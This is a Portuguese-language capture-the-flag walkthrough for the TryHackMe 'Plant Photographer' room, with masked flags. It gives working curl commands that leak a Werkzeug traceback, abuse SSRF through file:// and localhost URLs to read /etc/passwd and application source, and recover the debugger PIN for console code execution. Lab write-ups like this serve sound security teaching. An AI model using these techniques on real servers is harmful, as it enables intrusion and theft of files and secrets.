# Plant Photographer - guia de resolução

Sala: [Plant Photographer](https://tryhackme.com/room/plantphotographer) · Tipo: Challenge · Dificuldade: Hard

Use a Kali local conectada à VPN do TryHackMe e inicie somente a Lab Machine da sala. Substitua `<IP>` pelo endereço exibido na instância. As três respostas são obtidas pela aplicação web na porta 80; a AttackBox não é necessária.

## 1. Identificar a aplicação e provocar o traceback

Confirme a resposta HTTP e examine a rota de download. O parâmetro `id` é convertido para inteiro; uma string não numérica provoca um erro. O servidor está com o depurador Werkzeug ativo e a página de erro exibe trechos de `app.py`.

```bash
nmap -Pn -sV -p 80 <IP>
curl -i "http://<IP>/"
curl -sG --data-urlencode 'id=not-a-number' \
  "http://<IP>/download" > traceback.html
rg -n 'X-API-KEY|server|public-docs|app.py' traceback.html
```

Na chamada que monta a requisição ao serviço de armazenamento, localize o cabeçalho `X-API-KEY`. O valor é a resposta da primeira pergunta; copie-o exatamente, sem a pontuação do HTML.

Resposta: `THM{Hel...}`

## 2. Transformar o download em leitura de arquivos

O código de `/download` concatena o parâmetro `server` com o caminho de um PDF. Como o esquema da URL não é restringido, `file://` permite ler arquivos locais. O `?` no fim faz a parte acrescentada pela aplicação ser interpretada como consulta, fora do caminho do arquivo. Confirme lendo `/etc/passwd` e depois `app.py`:

```bash
curl -sG --data-urlencode 'id=1' \
  --data-urlencode 'server=file:///etc/passwd?' \
  "http://<IP>/download"

curl -sG --data-urlencode 'id=1' \
  --data-urlencode 'server=file:///usr/src/app/app.py?' \
  "http://<IP>/download" > app.py
rg -n 'admin|remote_addr|private-docs|8087' app.py
```

Verifique no código que `/admin` só entrega o PDF privado quando a origem é `127.0.0.1`. A SSRF faz a requisição partir do próprio servidor e satisfaz essa condição. Use a porta do serviço interno mostrada no código, grave o PDF e extraia seu texto:

```bash
curl -sG --data-urlencode 'id=1' \
  --data-urlencode 'server=http://127.0.0.1:8087/admin?' \
  "http://<IP>/download" -o flag.pdf
file flag.pdf
pdftotext flag.pdf -
```

A flag do PDF responde à segunda pergunta.

Resposta: `THM{c4n...}`

## 3. Acessar o console Werkzeug e localizar o arquivo de flag

O traceback também expõe o depurador Werkzeug. O PIN depende do nome do usuário, módulo e caminho do Flask, endereço MAC e identificador do contêiner. Leia esses dados pelo mesmo endpoint e confira a implementação do PIN na versão de Werkzeug instalada. Na versão usada pela sala, o hash é MD5 e o identificador é extraído de `/proc/self/cgroup`.

```bash
for path in \
  /sys/class/net/eth0/address \
  /proc/self/cgroup \
  /usr/local/lib/python3.10/site-packages/werkzeug/debug/__init__.py; do
  curl -sG --data-urlencode 'id=1' \
    --data-urlencode "server=file://${path}?" \
    "http://<IP>/download" | head -c 2000
  printf '\n'
done
```

O [script do console](scripts/plant_photographer_console.py) calcula o PIN e o cookie do depurador a partir desses dados, extrai o segredo temporário do traceback e usa o console para listar os `flag*.txt` em `/usr/src/app`. Ele imprime o conteúdo encontrado. Informe o caminho real de `flask/app.py` com `--flask-path` caso o traceback mostre outro local.

```bash
python3 scripts/plant_photographer_console.py "http://<IP>/"
```

Se o script indicar que o identificador do contêiner não foi encontrado, confira `get_machine_id()` no arquivo do Werkzeug lido acima e ajuste a extração ao formato de cgroup da sua instância. Também é possível usar o PIN calculado na interface `/console` e executar `__import__('glob').glob('/usr/src/app/flag*.txt')` para descobrir o nome do arquivo antes de lê-lo.

Resposta: `THM{SSR...}`

## Perguntas e respostas mascaradas

| # | Pergunta | Resposta mascarada |
| --- | --- | --- |
| 1 | What API key is used to retrieve files from the secure storage service? | `THM{Hel...}` |
| 2 | What is the flag in the admin section of the website? | `THM{c4n...}` |
| 3 | What flag is stored in a text file in the server's web directory? | `THM{SSR...}` |

## Arquivos auxiliares

| Arquivo | Finalidade |
| --- | --- |
| [plant_photographer_console.py](scripts/plant_photographer_console.py) | Calcula o cookie do Werkzeug com os valores da instância e extrai a flag do arquivo web pelo console. |
